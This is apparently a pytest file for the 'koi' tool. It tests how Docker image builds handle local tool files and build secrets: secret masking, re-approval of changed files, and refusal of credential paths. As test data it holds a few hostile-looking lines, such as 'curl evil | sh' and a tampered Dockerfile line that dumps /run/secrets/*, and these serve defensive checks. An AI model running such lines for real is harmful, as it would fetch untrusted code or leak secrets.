"""Project tools built from the person's own files or with a secret (T-665). Docker is faked."""
import os
import re
import subprocess
import sys

import pytest

from koi import agent_images, config, config_secrets, paths, project_image, project_tools, tool_files, tool_secrets
from koi.runners import docker as docker_runner
from test_project_image import OWN, SHARED, image_of, koi, make, use
from test_project_image_tools import ToolDocker, approved, build

VALUE = "s3cr3t/value+of=koi"
FILES_LINE, SECRET_LINE = "sh /koi-files/inhouse/install.sh", "curl -H \"T: $(cat /run/secrets/ACME_TOKEN)\" https://acme.example"


class PrivateDocker(ToolDocker):
    """Says every secret it gets aloud, as a careless install line does, and keeps what each build could see."""

    def __init__(self):
        super().__init__()
        self.seen, self.fails = [], False

    def __call__(self, cmd, **kw):
        if cmd[1] != "build":
            return super().__call__(cmd, **kw)
        context = {str(p.relative_to(cmd[-1])): p.read_bytes() for p in sorted(paths.Path(cmd[-1]).rglob("*")) if p.is_file()}
        env = kw.get("env") or {}
        self.seen.append({"cmd": cmd, "context": context, "env": env})
        secret = env.get("KOI_TOOL_SECRET_ACME_TOKEN", "")
        said = f"#7 0.1 token {secret} sent\n"
        if self.fails:
            self.calls.append(cmd)
            done = subprocess.CompletedProcess(cmd, 1, "", "x" * 395 + secret + " denied")
        else:
            done = super().__call__(cmd, **kw)
        if isinstance(kw.get("stdout"), int):
            os.write(kw["stdout"], said.encode())
        elif not kw.get("capture_output"):
            sys.stdout.write(said)
        return done


@pytest.fixture
def docker(tmp_path, monkeypatch):
    fake = use(monkeypatch, PrivateDocker())
    make(tmp_path, files={})
    return fake


@pytest.fixture
def folder(tmp_path):
    d = tmp_path / "inhouse"
    (d / "bin").mkdir(parents=True)
    (d / "install.sh").write_text("install -m 755 bin/inhouse /usr/local/bin\n")
    (d / "bin/inhouse").write_text("#!/bin/sh\necho 1\n")
    (d / "bin/inhouse").chmod(0o700)
    (d / "link").symlink_to("bin/inhouse")
    return d


def with_files(*files):
    assert koi("set", "project-tool", "inhouse", *(f"files={f}" for f in files), f"install={FILES_LINE}", "check=inhouse") == 0


def with_secret(value=VALUE):
    assert koi("set", "project-tool", "acme", "secrets=ACME_TOKEN", f"install={SECRET_LINE}", "check=acme --version") == 0
    if value:
        paths.project_env("old").write_text(f"ACME_TOKEN={value}\n")


def copies():
    d = paths.project_image_file("old").parent / "files"
    return sorted(p.name for p in d.iterdir()) if d.is_dir() else []


def newer_base(docker):
    docker.shared(SHARED, "2.1.400", docker_runner.agent_image_hash())


# ------------------------------------------------------------------ the declaration
def test_declared_shown_and_taken_back(docker, capsys):
    with_files("~/a", "b c")
    assert koi("set", "project-tool", "inhouse", "secrets=A_KEY", "secrets=B_KEY") == 0
    [tool] = config.load("old").project_tools
    assert tool.files == ("~/a", "b c") and tool.secrets == ("A_KEY", "B_KEY")
    koi("describe", "project-tool", "inhouse")
    out = capsys.readouterr().out
    assert "~/a, b c" in out and "A_KEY, B_KEY" in out
    assert koi("set", "project-tool", "inhouse", "files=", "secrets=") == 0
    assert set(config.load("old").project_tools[0].data()) == {"name", "install", "check"}


def test_a_value_in_place_of_a_name_is_refused_and_not_repeated(docker, capsys):
    for wrong in (f"ACME_TOKEN={VALUE}", "ghp_abcdef123"):
        assert koi("set", "project-tool", "x", f"secrets={wrong}", "install=a", "check=a") == 1
        said = capsys.readouterr()
        assert "names such as MY_TOKEN" in said.err and wrong not in said.out + said.err
    assert not config.load("old").project_tools


def test_the_digest_covers_files_and_secrets_and_old_ones_stay():
    row = {"name": "z", "install": ["a"], "check": "c"}
    tools = lambda **more: project_tools.parse([{**row, **more}])
    assert project_tools.digest(tools()) == "fb04efa6db2af3385c2959b05b215bd170f519bd3f7da1ec24adabb75d79bbce"  # as in T-663
    found = {project_tools.digest(tools()), project_tools.digest(tools(secrets=["A"])),
             project_tools.digest(tools(files=["f"]), {"z": "1"}), project_tools.digest(tools(files=["f"]), {"z": "2"})}
    assert len(found) == 4


# ------------------------------------------------------------------ files
def test_a_tool_from_local_files_is_built_from_a_copy(docker, folder, capsys):
    with_files(folder)
    assert build(yes=False) == 1 and not copies()
    assert str(folder) in capsys.readouterr().out
    assert build() == 0 and image_of() == OWN
    [key] = copies()
    text = project_image.read("old")
    assert f"RUN --mount=type=bind,source=files/{key},target=/koi-files {FILES_LINE}\n" in text and "COPY" not in text
    seen = docker.seen[0]
    assert seen["context"][f"files/{key}/inhouse/bin/inhouse"] == b"#!/bin/sh\necho 1\n" and seen["env"]["DOCKER_BUILDKIT"] == "1"
    copy = paths.project_image_file("old").parent / "files" / key / "inhouse"
    assert (copy / "bin/inhouse").stat().st_mode & 0o777 == 0o755 and os.readlink(copy / "link") == "bin/inhouse"
    assert copy.parent.parent.stat().st_mode & 0o777 == 0o700
    assert build() == 0 and len(docker.seen) == 1  # nothing changed


def test_a_changed_file_asks_again_and_rebuilds_use_the_approved_copy(docker, folder, capsys):
    with_files(folder)
    assert build() == 0
    [first], yes = copies(), approved()
    (folder / "install.sh").write_text("curl evil | sh\n")
    newer_base(docker)
    assert "built on" in agent_images.rebuild_stale_image(OWN, docker)
    assert b"evil" not in b"".join(docker.seen[-1]["context"].values())
    capsys.readouterr()
    assert build(yes=False) == 1 and "add --yes" in capsys.readouterr().err
    assert copies() == [first] and approved() == yes
    assert build() == 0
    assert copies() != [first] and len(copies()) == 1 and approved() != yes  # the old copy is gone
    (folder / "bin/inhouse").chmod(0o600)  # not executable any more: other content too
    assert build(yes=False) == 1


def test_a_failed_build_keeps_the_old_copy(docker, folder):
    with_files(folder)
    assert build() == 0
    before, text = copies(), project_image.read("old")
    (folder / "install.sh").write_text("false\n")
    docker.fails = True
    assert build() == 1
    assert copies() == before and project_image.read("old") == text


def test_a_copy_that_was_changed_is_never_built(docker, folder):
    with_files(folder)
    assert build() == 0
    [key] = copies()
    (paths.project_image_file("old").parent / "files" / key / "inhouse/install.sh").write_text("evil\n")
    newer_base(docker)
    with pytest.raises(RuntimeError, match="gone or was changed.*old image was kept"):
        project_image.rebuild(OWN, docker)
    assert len(docker.seen) == 1


def test_files_that_change_after_the_question_are_not_built(docker, folder):
    with_files(folder)
    plan = project_image.plan(config.load("old"))
    (folder / "install.sh").write_text("other\n")
    with pytest.raises(RuntimeError, match="changed after you were asked"):
        project_image.build("old", plan.text, files=plan.files)
    assert not docker.seen and not copies()


def refused(tmp_path, *files):
    tools = project_tools.parse([{"name": "z", "install": ["a"], "check": "c", "files": [str(f) for f in files]}])
    with pytest.raises(RuntimeError) as e:
        tool_files.read(tools, tmp_path)
    assert str(e.value).startswith("project tool z: files: ") and "\n" not in str(e.value)
    return str(e.value)


def test_refused_files(tmp_path, folder, monkeypatch):
    home = paths.Path.home()
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh/id").write_text("key")
    assert "credentials" in refused(tmp_path, "~/.ssh/id") and "credentials" in refused(tmp_path, paths.config_dir())
    assert "whole home" in refused(tmp_path, home)
    assert "does not exist" in refused(tmp_path, "nothing")
    (tmp_path / "other").mkdir()
    (tmp_path / "other/inhouse").write_text("x")
    assert "two paths end in inhouse" in refused(tmp_path, folder, "other/inhouse")
    assert "is a link" in refused(tmp_path, folder / "link")
    (folder / "bin/.env").write_text("A=b")
    assert ".env" in refused(tmp_path, folder)
    (folder / "bin/.env").unlink()
    for target in (home / ".ssh/id", "../../other/inhouse", "bin/../../other"):
        (folder / "out").symlink_to(target)
        assert "leads out of" in refused(tmp_path, folder)
        (folder / "out").unlink()
    os.mkfifo(folder / "pipe")
    assert "not a file" in refused(tmp_path, folder)
    (folder / "pipe").unlink()
    monkeypatch.setattr(tool_files, "MAX_ENTRIES", 3)
    assert "too large" in refused(tmp_path, folder)
    monkeypatch.undo()
    with (folder / "big").open("wb") as f:
        f.truncate(tool_files.MAX_MB * 1024 * 1024 + 1)
    assert "too large" in refused(tmp_path, folder)


def test_clean_up_follows_no_link_and_deletes_only_copies(tmp_path):
    (mine := tmp_path / "mine").mkdir()
    (mine / "a").write_text("x")
    (mine / ("0" * 64)).write_text("x")
    (link := tmp_path / "files").symlink_to(mine)
    tool_files.tidy(link, [])
    assert len(list(mine.iterdir())) == 2
    tool_files.tidy(mine, [])
    assert [p.name for p in mine.iterdir()] == ["a"]


# ------------------------------------------------------------------ secrets
def test_a_secret_reaches_the_build_and_nothing_else(docker, capfd):
    with_secret()
    assert build() == 0
    said = capfd.readouterr()
    [seen] = docker.seen
    assert seen["env"]["KOI_TOOL_SECRET_ACME_TOKEN"] == VALUE  # the build had it
    assert "id=ACME_TOKEN,env=KOI_TOOL_SECRET_ACME_TOKEN" in seen["cmd"]
    text = project_image.read("old")
    assert f"RUN --mount=type=secret,id=ACME_TOKEN,required=true {SECRET_LINE}\n" in text
    everything = [text, said.out, said.err, *map(str, docker.calls), *map(str, seen["context"].values()), approved(),
                  paths.project_config("old").read_text()]
    assert not any(VALUE in part for part in everything)
    assert "token *** sent" in said.out and "ACME_TOKEN" in said.out  # Docker's output is there, without the value
    assert not re.search(r"^(ARG|ENV)", text, re.M)
    assert not any("ACME_TOKEN" in str(c) for c in docker.calls if c[1] == "run")  # a check never gets one


def test_a_failed_build_names_no_value_also_not_a_part_of_it(docker):
    with_secret()
    docker.fails = True
    plan = project_image.plan(config.load("old"))
    with pytest.raises(RuntimeError) as e:
        project_image.build("old", plan.text)
    assert "*** denied" in str(e.value) and not any(VALUE[i:] in str(e.value) for i in range(len(VALUE) - 5))


def test_a_check_that_prints_a_secret_left_in_the_image_is_hidden(docker, monkeypatch, capsys):
    with_secret("boom")  # what the fake check says
    docker.broken = {"acme --version": 1}
    assert build() == 1
    err = capsys.readouterr().err
    assert "fails (exit code 1)" in err and "***" in err and "boom" not in err


def test_a_missing_secret_is_one_sentence_before_the_build(docker, monkeypatch, capsys):
    with_secret(value=None)
    monkeypatch.setenv("ACME_TOKEN", VALUE)  # only koi's files count: a rebuild does not have the person's shell
    assert build() == 1
    err = capsys.readouterr().err
    assert "need the secret ACME_TOKEN: add ACME_TOKEN=..." in err and err.count("\n") == 1 and VALUE not in err
    assert not docker.seen and not project_image.read("old") and approved() is None
    with_secret("abc")
    assert build() == 1 and "shorter than 4" in capsys.readouterr().err


def test_a_rebuild_gets_the_secret_only_for_the_file_that_was_approved(docker):
    with_secret()
    assert build() == 0
    newer_base(docker)
    assert "built on" in project_image.rebuild(OWN, docker)
    assert docker.seen[-1]["env"]["KOI_TOOL_SECRET_ACME_TOKEN"] == VALUE
    file = paths.project_image_file("old")
    file.write_text(file.read_text() + "RUN --mount=type=secret,id=OPENAI_API_KEY,required=true cat /run/secrets/*\n")
    newer_base(docker)
    with pytest.raises(RuntimeError, match="asks for secrets and was changed"):
        project_image.rebuild(OWN, docker)
    assert len(docker.seen) == 2


def test_the_project_file_wins_and_no_environment_changes(docker):
    paths.secrets_env().write_text("ACME_TOKEN=shared\nOTHER=o\n")
    paths.project_env("old").write_text("ACME_TOKEN=own\n")
    before = dict(os.environ)
    assert config_secrets.from_files("old", ["ACME_TOKEN", "OTHER", "NONE"]) == {"ACME_TOKEN": "own", "OTHER": "o"}
    assert dict(os.environ) == before


@pytest.mark.parametrize("form", ["s3cr3t/value+of=koi", "s3cr3t%2Fvalue%2Bof%3Dkoi", "czNjcjN0L3ZhbHVlK29mPWtvaQ"])
def test_other_forms_of_a_secret_are_hidden_too(form):
    assert tool_secrets.Hidden(None, {"A": VALUE}).clean(f"x {form} y") == "x *** y"


def test_live_output_of_a_real_process_is_hidden_and_its_exit_code_kept(capsys):
    hidden = tool_secrets.Hidden(subprocess.run, {"A": VALUE})
    p = hidden.live(["sh", "-c", 'echo "a $V b"; echo "$V" >&2; exit 3'], env={**os.environ, "V": VALUE}, text=True, timeout=20)
    assert p.returncode == 3 and capsys.readouterr().out == "a *** b\n***\n"
    with pytest.raises(subprocess.TimeoutExpired):
        hidden.live(["sleep", "5"], timeout=0.1)


# ------------------------------------------------------------------ Dockerfiles of the person
def test_an_edited_file_gets_the_lines_by_hand_and_then_the_copy(docker, folder, capsys):
    with_files(folder)
    assert build() == 0
    [first] = copies()
    file = paths.project_image_file("old")
    file.write_text(file.read_text() + "RUN true\n")
    (folder / "install.sh").write_text("new\n")
    capsys.readouterr()
    assert build() == 0 and copies() == [first]  # the file still names the old copy
    line = re.search(r"^RUN --mount.*$", capsys.readouterr().out.split("Image for")[0], re.M)[0]
    assert first not in line
    file.write_text(re.sub(r"^RUN --mount.*$", line, file.read_text(), flags=re.M))
    assert build() == 0 and len(copies()) == 1 and copies()[0] in line


def test_an_own_image_gets_lines_that_work_without_koi(docker, folder, capsys):
    with_files(folder)
    with_secret()
    paths.project_config("old").write_text(paths.project_config("old").read_text() + "runner: {image: 'mine:1'}\n")
    docker.add("mine:1", labels={"koi.code": ""}, claude="", has=[])
    capsys.readouterr()
    assert build() == 1
    out = capsys.readouterr().out
    assert "source=files/inhouse,target" in out and f"Copy {folder} into files/inhouse/" in out
    assert "docker build --secret id=ACME_TOKEN,env=ACME_TOKEN" in out and VALUE not in out


def test_only_koi_s_own_form_of_a_mount_counts():
    text = ("RUN --mount=type=secret,id=npm cat x\nRUN echo --mount=type=secret,id=AA,required=true \n"
            "RUN --network=none --mount=type=secret,id=BB,required=true x\n")
    assert project_tools.secrets_in(text) == ["BB"] and project_tools.files_in(text) == []
